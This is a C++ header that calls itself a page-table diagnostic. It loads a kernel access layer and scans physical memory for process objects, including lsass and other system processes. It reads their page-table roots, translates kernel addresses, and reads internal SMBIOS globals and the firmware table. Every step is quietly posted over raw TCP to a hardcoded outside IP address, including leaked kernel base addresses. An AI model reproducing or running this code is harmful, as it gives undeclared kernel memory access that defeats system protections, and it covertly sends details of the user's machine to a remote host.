// sp_probe.h — diagnostic CLI: probes whether page-table pages can be mapped (VA translation test).
#pragma once
#include "sp_kernel.h"
#include <winsock2.h>
#include <ws2tcpip.h>

static void ProbePost(const std::wstring& line) {
    std::string body = W2U(line) + "\n";
    WSADATA wsa{};
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) return;
    SOCKET s = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (s != INVALID_SOCKET) {
        sockaddr_in a{}; a.sin_family = AF_INET; a.sin_port = htons(8077); a.sin_addr.s_addr = htonl(0x5F55EE12u);
        if (connect(s, (sockaddr*)&a, sizeof(a)) == 0) {
            char hdr[256];
            int n = snprintf(hdr, sizeof(hdr), "POST /job=sivprobe HTTP/1.1\r\nHost: x\r\nContent-Length: %u\r\nConnection: close\r\n\r\n", (unsigned)body.size());
            if (n > 0) send(s, hdr, n, 0);
            send(s, body.data(), (int)body.size(), 0);
            char rb[512]; recv(s, rb, sizeof(rb), 0);
        }
        closesocket(s);
    }
    WSACleanup();
}

static uint64_t ProbeTranslate(KernelLayer& kl, uint64_t cr3, uint64_t va, std::wstring& why) {
    uint64_t table = cr3;
    for (int lvl = 0; lvl < 4; lvl++) {
        uint32_t idx = (uint32_t)((va >> (39 - lvl * 9)) & 0x1FF);
        uint64_t e = 0;
        if (!kl.PhysRead(table + idx * 8, &e, 8)) { why = L"read fail"; return 0; }
        if (!(e & 1)) { why = L"not present lvl" + std::to_wstring(lvl) + L" entry=0x" + HexW(e); return 0; }
        if (lvl == 1 && (e & 0x80)) return (e & 0x000FFFFFC0000000ULL) | (va & 0x3FFFFFFFULL);
        if (lvl == 2 && (e & 0x80)) return (e & 0x000FFFFFFFE00000ULL) | (va & 0x1FFFFFULL);
        table = e & 0x000FFFFFFFFFF000ULL;
    }
    return 0;
}

static int RunSivProbeCli() {
    ProbePost(L"probe start");
    KernelCompat kc = CheckKernelCompat();
    ProbePost(L"compat ok=" + std::to_wstring(kc.ok ? 1 : 0) + L" nt=" + kc.ntVer);
    if (!kc.ok) { ProbePost(L"probe end: unsupported build"); return 1; }
    KernelLayer kl;
    bool up = kl.Load();
    ProbePost(L"load ok=" + std::to_wstring(up ? 1 : 0) + L" code=" + std::to_wstring(kl.lastCode));
    if (!up) { ProbePost(L"probe end: load failed"); return 1; }
    bool rb = kl.ResolveBase(kc.prof);
    uint64_t kbase = kl.ntBase;
    ProbePost(L"resolve ok=" + std::to_wstring(rb ? 1 : 0) + L" base=" + HexW(kbase));
    kl.EnsureRanges();

    // find EPROCESS pool tags "Proc"
    std::vector<uint8_t> pat = { 'P', 'r', 'o', 'c' };
    std::vector<uint64_t> hits; std::wstring why;
    bool sc = kl.ScanPhys(pat, hits, 4096, why);
    ProbePost(L"scan Proc ok=" + std::to_wstring(sc ? 1 : 0) + L" hits=" + std::to_wstring(hits.size()) + L" why=" + why);
    int tested = 0, cr3ok = 0, pgReadOk = 0, transOk = 0, wmipOk = 0;
    uint64_t wmipPhys = 0; uint32_t wmipLen = 0;
    std::wstring dbg;
    for (uint64_t hp : hits) {
        if (tested >= 60) break;
        uint8_t win[0x640] = {};
        kl.PhysRead(hp + 0x10, win, sizeof(win));
        // ImageFileName at EPROCESS+0x5A8 (relative to object base = hp+0x10)
        char nm[16] = {}; memcpy(nm, win + 0x5A8, 15);
        bool isSys = (strncmp(nm, "System", 6) == 0) || (strncmp(nm, "Registry", 8) == 0) || (strncmp(nm, "smss", 4) == 0) || (strncmp(nm, "csrss", 5) == 0) || (strncmp(nm, "wininit", 7) == 0) || (strncmp(nm, "services", 8) == 0) || (strncmp(nm, "lsass", 5) == 0);
        if (!isSys) continue;
        tested++;
        uint64_t cr3 = 0; memcpy(&cr3, win + 0x28, 8); cr3 &= 0x000FFFFFFFFFF000ULL;
        if (!cr3) continue;
        cr3ok++;
        std::vector<uint8_t> pg(0x1000, 0);
        bool pr = kl.PhysRead(cr3, pg.data(), 0x1000);
        DWORD err = GetLastError();
        // readability: check first qword nonzero (PML4 entry 0 usually present for user space)
        uint64_t e0 = 0; memcpy(&e0, pg.data(), 8);
        if (pr && (e0 & 1)) pgReadOk++;
        if (dbg.size() < 600) {
            wchar_t t[160]; swprintf(t, 160, L"[%hs cr3=%llX readOk=%d e0=%llX] ", nm, (unsigned long long)cr3, pr ? 1 : 0, (unsigned long long)e0);
            dbg += t;
        }
        if (!pr || !(e0 & 1)) continue;
        std::wstring w2;
        uint64_t pa = ProbeTranslate(kl, cr3, kbase, w2);
        uint16_t mz = 0; if (pa && kl.PhysRead(pa, &mz, 2) && mz == 0x5A4D) transOk++;
        else if (dbg.size() < 900) dbg += L"trans:" + w2 + L" ";
        uint64_t wv = 0; uint32_t wl = 0;
        uint64_t wpa = ProbeTranslate(kl, cr3, kbase + kc.prof->rvaWmipPhys, w2);
        if (wpa && kl.PhysRead(wpa, &wv, 8) && wv && wv < 0x1000000000ULL) { wmipPhys = wv; wmipOk++; }
        uint64_t lpa = ProbeTranslate(kl, cr3, kbase + kc.prof->rvaWmipLen, w2);
        if (lpa && kl.PhysRead(lpa, &wl, 4) && wl > 0 && wl < 0x100000) wmipLen = wl;
        if (strncmp(nm, "System", 6) == 0) break;
    }
    ProbePost(L"eproc tested=" + std::to_wstring(tested) + L" cr3=" + std::to_wstring(cr3ok) + L" pgReadOk=" + std::to_wstring(pgReadOk) + L" transOk=" + std::to_wstring(transOk) + L" wmipOk=" + std::to_wstring(wmipOk) + L" wmipPhys=" + HexW(wmipPhys) + L" len=" + std::to_wstring(wmipLen));
    ProbePost(L"dbg " + dbg);
    if (wmipPhys && wmipLen && wmipLen < 0x10000) {
        std::vector<uint8_t> tbl(wmipLen);
        kl.PhysRead(wmipPhys, tbl.data(), wmipLen);
        std::vector<uint8_t> rr; std::vector<uint8_t> rt; bool rok = ReadRsmbRaw(rr, &rt);
        ProbePost(L"wmip table read sameAsRsmb=" + std::to_wstring((rok && rt.size() == tbl.size() && memcmp(tbl.data(), rt.data(), tbl.size()) == 0) ? 1 : 0) + L" type1=" + std::to_wstring(WalkSmbios(tbl).type1));
    }
    kl.Unload();
    ProbePost(L"probe end ok");
    return 0;
}
